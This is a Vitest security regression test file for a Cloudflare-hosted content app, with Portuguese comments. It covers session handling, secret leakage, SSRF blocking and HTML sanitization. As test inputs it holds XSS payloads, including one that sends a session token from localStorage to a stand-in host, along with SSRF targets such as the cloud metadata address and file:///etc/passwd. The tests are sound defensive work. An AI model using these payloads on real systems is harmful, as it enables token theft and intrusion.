import { describe, it, expect, vi, afterEach } from "vitest";
import { readFileSync, existsSync } from "node:fs";
import { execSync } from "node:child_process";
import { requireSession, loginRequired, signSession } from "../../cf-shared/session";
import { onRequest as fetchVideo } from "../../functions/api/fetch-video";
import { onRequest as whisperTranscribe } from "../../functions/api/whisper-transcribe";
import { onRequest as lateOauth } from "../../functions/api/late-oauth";
import { onRequest as serveMedia } from "../../functions/media/[[path]]";
import { createAutomation, triggerAutomations } from "../../cf-shared/automations";
import { transcribeAudio, uploadVideoToCloudinary } from "../../cf-shared/subtitles";
import {
  parseGeneratedContent,
  sanitizeArticleBodyHtml,
  sanitizePreviewHtml,
} from "../../cf-shared/contentStudio";
import { cleanSectionHtml } from "../../cf-shared/longForm";
import { clientIp } from "../../cf-shared/rateLimit";
import { criarConta, liberarConta } from "../../cf-shared/contas";
import { FALTA_ZERNIO } from "../../cf-shared/chavesDaConta";
import { sanitizeArticleHtml } from "../../cf-shared/articleRevision";
import { normalizeSiteUrl, uploadFeaturedImage } from "../../cf-shared/wordpress";
import { extractUrl } from "../../cf-shared/scraping";
import { assertSafeRemoteUrl } from "../../workers/video-editor/src/download";
import { onRequest as apiKeys } from "../../functions/api/keys";
import { onRequest as minhaConta } from "../../functions/api/minha-conta";

afterEach(() => {
  vi.unstubAllGlobals();
});

// Estes testes guardam decisões de segurança, não comportamento de tela. Cada
// um existe porque a falha oposta esteve no ar — e uma chave que vaza continua
// vazada depois de qualquer conserto.

const pedido = (token?: string) =>
  new Request("https://app.exemplo/api/keys", {
    headers: token ? { authorization: `Bearer ${token}` } : {},
  });

describe("a sessão falha FECHADA", () => {
  it("SEM APP_PASSWORD, NADA PASSA", async () => {
    // Antes isto devolvia `true` e abria todo endpoint protegido para a
    // internet — inclusive /api/keys, que devolve as chaves em texto puro.
    expect(await requireSession(pedido(), {})).toBe(false);
    expect(await requireSession(pedido("qualquer-coisa"), {})).toBe(false);
  });

  it("com senha configurada, só passa quem tem token válido", async () => {
    const env = { APP_PASSWORD: "senha-do-dono" };
    expect(await requireSession(pedido(), env)).toBe(false);
    expect(await requireSession(pedido("token-inventado"), env)).toBe(false);

    const valido = await signSession(env.APP_PASSWORD, 3600);
    expect(await requireSession(pedido(valido), env)).toBe(true);
  });

  it("token assinado com OUTRA senha é recusado", async () => {
    const alheio = await signSession("senha-de-outra-instalacao", 3600);
    expect(await requireSession(pedido(alheio), { APP_PASSWORD: "senha-do-dono" })).toBe(false);
  });

  it("token expirado é recusado", async () => {
    const env = { APP_PASSWORD: "senha-do-dono" };
    const vencido = await signSession(env.APP_PASSWORD, -10);
    expect(await requireSession(pedido(vencido), env)).toBe(false);
  });

  it("loginRequired continua dizendo a verdade para a tela de login", () => {
    expect(loginRequired({})).toBe(false);
    expect(loginRequired({ APP_PASSWORD: "x" })).toBe(true);
  });
});

describe("nenhuma chave nasce dentro do pacote do navegador", () => {
  const fonte = (caminho: string) => readFileSync(caminho, "utf-8");

  /** Só o código: um comentário citando o padrão não é o padrão em uso. */
  const semComentarios = (caminho: string) =>
    fonte(caminho)
      .replace(/\/\*[\s\S]*?\*\//g, "")
      .replace(/^\s*\/\/.*$/gm, "");

  it("getApiKey NÃO lê variável de build", () => {
    // Variável VITE_ é colada no JavaScript entregue ao navegador: a chave
    // virava parte pública do site, sem sessão que a protegesse.
    expect(semComentarios("src/services/apiKeyService.ts")).not.toContain("import.meta.env");
  });

  it("nenhum serviço do cliente pede chave por VITE_", () => {
    // Acesso por colchete é o perigoso: significa nome de variável vindo de
    // dado, que o verificador de pacote não consegue prever.
    const arquivos = execSync(
      // src/test fica de fora: este próprio arquivo cita o padrão que procura.
      "grep -rl 'import.meta.env\\[' src/ --include=*.ts --include=*.tsx --exclude-dir=test || true",
      { encoding: "utf-8" },
    )
      .trim()
      .split("\n")
      .filter(Boolean)
      .filter((caminho) => semComentarios(caminho).includes("import.meta.env["));
    expect(arquivos, `arquivos lendo env dinamicamente: ${arquivos.join(", ")}`).toEqual([]);
  });

  it("o verificador de pacote existe e está ligado ao build", () => {
    // Um guarda que depende de alguém lembrar de rodar não guarda nada.
    expect(existsSync("scripts/checar-bundle.mjs")).toBe(true);
    const pkg = JSON.parse(fonte("package.json"));
    expect(pkg.scripts.build).toContain("check:bundle");
  });

  it("o .env não é versionado", () => {
    let rastreados = "";
    try {
      rastreados = execSync("git ls-files .env", { encoding: "utf-8", stdio: ["pipe", "pipe", "ignore"] }).trim();
    } catch {
      // Em ambientes sem repositório .git (ex: container ou zip extraído), valida apenas o .gitignore
    }
    expect(rastreados, "o .env voltou a ser versionado").toBe("");
    expect(fonte(".gitignore")).toContain(".env");
  });
});

describe("o token do MCP não anda pela URL", () => {
  const middleware = readFileSync("functions/_middleware.ts", "utf-8");

  it("só é lido da query com MCP_ALLOW_URL_TOKEN ligado explicitamente", () => {
    // Uma URL vai para o log do servidor, para o histórico do navegador e para
    // o Referer. O segredo que abre 84 ferramentas não pode morar lá por padrão.
    expect(middleware).toContain('env.MCP_ALLOW_URL_TOKEN === "true"');
    expect(middleware).not.toMatch(/const token = bearer \|\| url\.searchParams\.get\("token"\)/);
  });
});

describe("a rota das chaves não convida a internet", () => {
  it("sem curinga de CORS", () => {
    // A tela roda no mesmo domínio da função; o curinga só serviria para
    // páginas de terceiros tentarem.
    const texto = readFileSync("functions/api/keys.ts", "utf-8");
    expect(texto).not.toContain('"Access-Control-Allow-Origin": "*"');
  });
});

describe("proteção contra SSRF nas rotas de mídia, transcrição e automações", () => {
  it("fetch-video bloqueia endereços privados, IPv6 local e redirecionamentos para 127.0.0.1", async () => {
    const env = { APP_PASSWORD: "senha-do-dono" };
    const token = await signSession(env.APP_PASSWORD, 3600);
    const fetchSpy = vi.fn();
    vi.stubGlobal("fetch", fetchSpy);

    for (const alvo of [
      "http://0.0.0.0/video.mp4",
      "http://[::1]/video.mp4",
      "http://172.16.0.1/video.mp4",
      "http://169.254.169.254/latest/meta-data",
      "http://servidor.internal/video.mp4",
    ]) {
      const r = await fetchVideo({
        request: new Request(`https://app.exemplo/api/fetch-video?url=${encodeURIComponent(alvo)}`, {
          headers: { authorization: `Bearer ${token}` },
        }),
        env,
      });
      expect(r.status).toBe(400);
    }
    expect(fetchSpy).not.toHaveBeenCalled();

    // Redirecionamento 302 para rede privada também é barrado antes do segundo salto
    fetchSpy.mockResolvedValueOnce(
      new Response(null, { status: 302, headers: { location: "http://127.0.0.1:8080/secret.mp4" } }),
    );
    const redirectRes = await fetchVideo({
      request: new Request("https://app.exemplo/api/fetch-video?url=https%3A%2F%2Fcdn.exemplo.com%2Fv.mp4", {
        headers: { authorization: `Bearer ${token}` },
      }),
      env,
    });
    expect(redirectRes.status).toBe(400);
    expect(fetchSpy).toHaveBeenCalledTimes(1);
  });

  it("whisper-transcribe e subtitles bloqueiam audioUrl/videoUrl apontando para rede privada", async () => {
    const env = { APP_PASSWORD: "senha-do-dono", OPENAI_API_KEY: "sk-teste" };
    const token = await signSession(env.APP_PASSWORD, 3600);
    const fetchSpy = vi.fn();
    vi.stubGlobal("fetch", fetchSpy);

    const res = await whisperTranscribe({
      request: new Request("https://app.exemplo/api/whisper-transcribe", {
        method: "POST",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        body: JSON.stringify({ audioUrl: "http://169.254.169.254/latest/meta-data" }),
      }),
      env,
    });
    expect(res.status).toBe(400);
    expect(fetchSpy).not.toHaveBeenCalled();

    await expect(transcribeAudio("sk-teste", "http://127.0.0.1/audio.mp3")).rejects.toThrow(/rede privada/i);
    await expect(uploadVideoToCloudinary("cloud", "preset", "http://10.0.0.1/v.mp4")).rejects.toThrow(/rede privada/i);
    expect(fetchSpy).not.toHaveBeenCalled();
  });

  it("automações por webhook recusam URLs de rede interna no cadastro e no disparo", async () => {
    const dados = new Map<string, string>();
    const kv = {
      get: async (k: string) => dados.get(k) ?? null,
      put: async (k: string, v: string) => void dados.set(k, v),
      delete: async (k: string) => void dados.delete(k),
    };
    await expect(
      createAutomation(kv, {
        name: "Exfiltrar metadata",
        trigger: "post_published",
        action: "webhook",
        webhookUrl: "http://169.254.169.254/latest/meta-data",
      }),
    ).rejects.toThrow(/rede privada/i);

    // Mesmo se uma URL privada já estivesse gravada no KV, o disparo não faz fetch nela
    const fetchSpy = vi.fn();
    vi.stubGlobal("fetch", fetchSpy);
    dados.set(
      "automations",
      JSON.stringify([
        {
          id: "auto-1",
          name: "Legado",
          trigger: "post_published",
          action: "webhook",
          webhookUrl: "http://localhost:9000/hook",
          is_active: true,
          runs: 0,
          last_run: null,
        },
      ]),
    );
    await triggerAutomations(kv, "zernio-key", "post_published", {
      content: "oi",
      platforms: ["instagram"],
      sourceAccountIds: ["acc-1"],
      mediaUrls: [],
    });
    expect(fetchSpy).not.toHaveBeenCalled();
  });
});

describe("isolamento de chave Zernio no OAuth (/api/late-oauth)", () => {
  it("cliente sem chave Zernio própria não usa a ZERNIO_API_KEY do dono", async () => {
    const dados = new Map<string, string>();
    const kv = {
      get: async (k: string) => dados.get(k) ?? null,
      put: async (k: string, v: string) => void dados.set(k, v),
      delete: async (k: string) => void dados.delete(k),
      list: async ({ prefix }: { prefix: string }) => ({
        keys: [...dados.keys()].filter((k) => k.startsWith(prefix)).map((name) => ({ name })),
      }),
    };
    const criada = await criarConta(kv, { email: "cliente@loja.com", senha: "senha-segura-123" });
    const conta = await liberarConta(kv, criada.conta!, { dias: 30 });
    const tokenCliente = await signSession("senha-do-servidor", 3600, conta.id);

    const fetchSpy = vi.fn();
    vi.stubGlobal("fetch", fetchSpy);

    const res = await lateOauth({
      request: new Request("https://app.exemplo/api/late-oauth?platform=instagram", {
        headers: { authorization: `Bearer ${tokenCliente}` },
      }),
      env: {
        APP_PASSWORD: "senha-do-servidor",
        PMIA_CONTAS: "true",
        PMIA_DONO_EMAIL: "dono@postmulti.com.br",
        ZERNIO_API_KEY: "zernio-secreta-do-dono",
        PMIA_KV: kv,
      },
    });
    expect(res.status).toBe(500);
    const body = (await res.json()) as { error: string };
    expect(body.error).toBe(FALTA_ZERNIO);
    expect(fetchSpy).not.toHaveBeenCalled();
  });
});

describe("cabeçalhos anti-XSS na entrega de mídia (/media/*)", () => {
  it("inclui X-Content-Type-Options: nosniff e Content-Security-Policy sandbox", async () => {
    const bucket = {
      get: async () => ({
        body: new ReadableStream(),
        size: 42,
        writeHttpMetadata(h: Headers) {
          h.set("Content-Type", "image/svg+xml");
        },
      }),
      put: async () => undefined,
      delete: async () => undefined,
    };
    const res = await serveMedia({
      request: new Request("https://app.exemplo/media/2026-10-24/ Vetor.svg"),
      env: { PMIA_MEDIA: bucket },
      params: { path: ["2026-10-24", "vetor.svg"] },
    });
    expect(res.status).toBe(200);
    expect(res.headers.get("X-Content-Type-Options")).toBe("nosniff");
    expect(res.headers.get("Content-Security-Policy")).toContain("sandbox");
    expect(res.headers.get("Content-Security-Policy")).toContain("default-src 'none'");
  });
});

describe("higienização de HTML contra XSS no Content Studio", () => {
  it("remove <script>, handlers on*= e links javascript: do corpo gerado pela IA", () => {
    const sujo = `<p onclick="alert(1)">Texto <script>fetch('https://mal.example?t='+localStorage.getItem('pmia_session_token'))</script><img src="x" onerror="alert(2)"><a href="javascript:alert(3)">link</a><iframe src="https://mal.example"></iframe></p>`;
    const limpo = sanitizeArticleBodyHtml(sujo);
    expect(limpo).not.toContain("<script");
    expect(limpo).not.toContain("onclick");
    expect(limpo).not.toContain("onerror");
    expect(limpo).not.toContain("javascript:");
    expect(limpo).not.toContain("<iframe");
    expect(limpo).toContain("Texto");

    expect(cleanSectionHtml(`<h2>Seção</h2>${sujo}`)).not.toContain("<script");

    const parsed = parseGeneratedContent(`TITULO: Teste\nCORPO_HTML:\n${sujo}\nFAQ:\n`);
    expect(parsed.bodyHtml).not.toContain("<script");
    expect(parsed.bodyHtml).not.toContain("onerror");
  });

  it("sanitizePreviewHtml remove scripts de rastreamento/JSON-LD na prévia mas preserva iframe do YouTube", () => {
    const html = `<p>Artigo</p><iframe src="https://www.youtube-nocookie.com/embed/abc12345678" onload="evil()"></iframe><iframe src="https://evil.example/frame"></iframe><script type="application/ld+json">{"@context":"https://schema.org"}</script>`;
    const preview = sanitizePreviewHtml(html);
    expect(preview).toContain("youtube-nocookie.com/embed/abc12345678");
    expect(preview).not.toContain("onload=");
    expect(preview).not.toContain("evil.example");
    expect(preview).not.toContain("<script");
  });
});

describe("extração segura de IP para rate limit", () => {
  it("usa apenas o primeiro IP de X-Forwarded-For quando CF-Connecting-IP não está presente", () => {
    const req = new Request("https://app.exemplo/api/login", {
      headers: { "X-Forwarded-For": "203.0.113.5, 198.51.100.1, 10.0.0.1" },
    });
    expect(clientIp(req)).toBe("203.0.113.5");
  });
});

describe("endurecimento de sanitização HTML (SVG, MathML, /onerror e iframe srcdoc)", () => {
  it("bloqueia <svg>, <math>, <style>, atributos separados por barra (/onerror=) e srcdoc", () => {
    const vetor = [
      `<svg onload="alert(1)"><animate onbegin="alert(2)"/></svg>`,
      `<math><mtext><script>alert(3)</script></mtext></math>`,
      `<style>body{background:url("javascript:alert(4)")}</style>`,
      `<img src="x"/onerror="alert(5)">`,
      `<a href="  data:text/html;base64,PHNjcmlwdD5hbGVydCg2KTwvc2NyaXB0Pg==">clique</a>`,
    ].join("");

    for (const sanitizador of [sanitizeArticleBodyHtml, sanitizePreviewHtml, sanitizeArticleHtml]) {
      const limpo = sanitizador(vetor);
      expect(limpo).not.toContain("<svg");
      expect(limpo).not.toContain("<math");
      expect(limpo).not.toContain("<style");
      expect(limpo).not.toContain("onerror");
      expect(limpo).not.toContain("onload");
      expect(limpo).not.toContain("data:text/html");
    }

    const iframeComSrcdoc = `<iframe src="https://www.youtube-nocookie.com/embed/dQw4w9WgXcQ" srcdoc="<script>alert(1)</script>"/onload="evil()"></iframe>`;
    const preview = sanitizePreviewHtml(iframeComSrcdoc);
    expect(preview).toContain("youtube-nocookie.com/embed/dQw4w9WgXcQ");
    expect(preview).not.toContain("srcdoc");
    expect(preview).not.toContain("onload");

    const revisao = sanitizeArticleHtml(iframeComSrcdoc);
    expect(revisao).toContain("youtube-nocookie.com/embed/dQw4w9WgXcQ");
    expect(revisao).not.toContain("srcdoc");
    expect(revisao).not.toContain("onload");
  });
});

describe("proteção de chaves em /api/keys contra poluição de protótipo e sobrescrita por máscara", () => {
  it("rejeita __proto__/constructor e nunca sobrescreve chave real com marcador __configured_on_server__ ou ••••", async () => {
    const dados = new Map<string, string>();
    const kv = {
      get: async (k: string) => dados.get(k) ?? null,
      put: async (k: string, v: string) => void dados.set(k, v),
      delete: async (k: string) => void dados.delete(k),
    };
    const env = { APP_PASSWORD: "senha-do-dono", PMIA_KV: kv };
    const token = await signSession(env.APP_PASSWORD, 3600);

    // Salva chave real
    const r1 = await apiKeys({
      request: new Request("https://app.exemplo/api/keys", {
        method: "POST",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        body: JSON.stringify({ name: "openai", value: "sk-real-secret-key-12345" }),
      }),
      env,
    });
    expect(r1.status).toBe(200);

    // Tentativa de sobrescrever com o marcador de presença ou máscara visual é bloqueada
    const r2 = await apiKeys({
      request: new Request("https://app.exemplo/api/keys", {
        method: "POST",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        body: JSON.stringify({ name: "openai", value: "__configured_on_server__" }),
      }),
      env,
    });
    expect(r2.status).toBe(400);
    expect(JSON.parse(dados.get("api_keys")!).openai).toBe("sk-real-secret-key-12345");

    // Tentativa de enviar nome proibido (__proto__ / constructor)
    const r3 = await apiKeys({
      request: new Request("https://app.exemplo/api/keys", {
        method: "POST",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        body: JSON.stringify({ name: "constructor", value: "malicioso" }),
      }),
      env,
    });
    expect(r3.status).toBe(400);

    // Full replace preservando segredo real quando o cliente envia marcador de presença
    const r4 = await apiKeys({
      request: new Request("https://app.exemplo/api/keys", {
        method: "POST",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        body: JSON.stringify({
          keys: {
            openai: "••••••••2345",
            amazon_associate_tag: "minhatag-20",
          },
        }),
      }),
      env,
    });
    expect(r4.status).toBe(200);
    const salvo = JSON.parse(dados.get("api_keys")!);
    expect(salvo.openai).toBe("sk-real-secret-key-12345");
    expect(salvo.amazon_associate_tag).toBe("minhatag-20");
  });
});

describe("invalidação de sessões anteriores na troca de senha em /api/minha-conta", () => {
  it("invalida sessões emitidas antes da sessão que trocou a senha", async () => {
    const dados = new Map<string, string>();
    const kv = {
      get: async (k: string) => dados.get(k) ?? null,
      put: async (k: string, v: string) => void dados.set(k, v),
      delete: async (k: string) => void dados.delete(k),
      list: async ({ prefix }: { prefix: string }) => ({
        keys: [...dados.keys()].filter((k) => k.startsWith(prefix)).map((name) => ({ name })),
      }),
    };
    const criada = await criarConta(kv, { email: "cliente@seguro.com", senha: "senha-antiga-123" });
    const conta = await liberarConta(kv, criada.conta!, { dias: 30 });
    const env = { APP_PASSWORD: "senha-do-servidor", PMIA_CONTAS: "true", PMIA_KV: kv };

    vi.useFakeTimers({ toFake: ["Date"] });
    try {
      vi.setSystemTime(new Date("2026-10-01T10:00:00Z"));
      const sessaoRoubadaMaisAntiga = await signSession(env.APP_PASSWORD, 3600, conta.id);

      vi.setSystemTime(new Date("2026-10-01T10:05:00Z"));
      const sessaoAtual = await signSession(env.APP_PASSWORD, 3600, conta.id);

      vi.setSystemTime(new Date("2026-10-01T10:10:00Z"));
      const trocou = await minhaConta({
        request: new Request("https://app.exemplo/api/minha-conta", {
          method: "POST",
          headers: { authorization: `Bearer ${sessaoAtual}`, "content-type": "application/json" },
          body: JSON.stringify({ senhaAtual: "senha-antiga-123", senhaNova: "senha-nova-456" }),
        }),
        env,
      });
      expect(trocou.status).toBe(200);

      // A sessão mais antiga foi invalidada
      const tentativaAntiga = await minhaConta({
        request: new Request("https://app.exemplo/api/minha-conta", {
          headers: { authorization: `Bearer ${sessaoRoubadaMaisAntiga}` },
        }),
        env,
      });
      expect(tentativaAntiga.status).toBe(401);

      // A sessão atual que realizou a troca permanece ativa
      const tentativaAtual = await minhaConta({
        request: new Request("https://app.exemplo/api/minha-conta", {
          headers: { authorization: `Bearer ${sessaoAtual}` },
        }),
        env,
      });
      expect(tentativaAtual.status).toBe(200);
    } finally {
      vi.useRealTimers();
    }
  });
});

describe("proteção SSRF em WordPress, Central de Scraping e Video Editor", () => {
  it("normalizeSiteUrl e uploadFeaturedImage bloqueiam IPs privados, loopback e metadata", async () => {
    for (const proibido of [
      "http://127.0.0.1",
      "https://localhost/wp",
      "https://169.254.169.254",
      "https://10.0.0.5/blog",
      "https://192.168.1.10",
      "https://[::1]/wp",
      "https://painel.internal",
    ]) {
      expect(() => normalizeSiteUrl(proibido)).toThrow(/inválido|privada|interna/i);
    }

    const siteValido = {
      id: "s1",
      label: "Site",
      baseUrl: "https://meusite.com.br",
      username: "admin",
      appPassword: "abcd efgh",
    };
    await expect(
      uploadFeaturedImage(siteValido, "http://169.254.169.254/latest/meta-data", "capa.jpg"),
    ).rejects.toThrow(/inválida|bloqueada/i);
  });

  it("extractUrl na Central de Scraping e assertSafeRemoteUrl no Video Editor recusam endereços internos", async () => {
    await expect(extractUrl("jina", "http://127.0.0.1:8080/admin", {})).rejects.toThrow(/inválida|bloqueada/i);
    await expect(extractUrl("jina", "http://169.254.169.254/latest/meta-data", {})).rejects.toThrow(/inválida|bloqueada/i);

    expect(() => assertSafeRemoteUrl("http://127.0.0.1/video.mp4")).toThrow(/privado ou interno/i);
    expect(() => assertSafeRemoteUrl("http://169.254.169.254/latest/meta-data")).toThrow(/privado ou interno/i);
    expect(() => assertSafeRemoteUrl("file:///etc/passwd")).toThrow(/Protocolo não permitido/i);
    expect(assertSafeRemoteUrl("https://cdn.exemplo.com.br/video.mp4")).toBe("https://cdn.exemplo.com.br/video.mp4");
  });
});

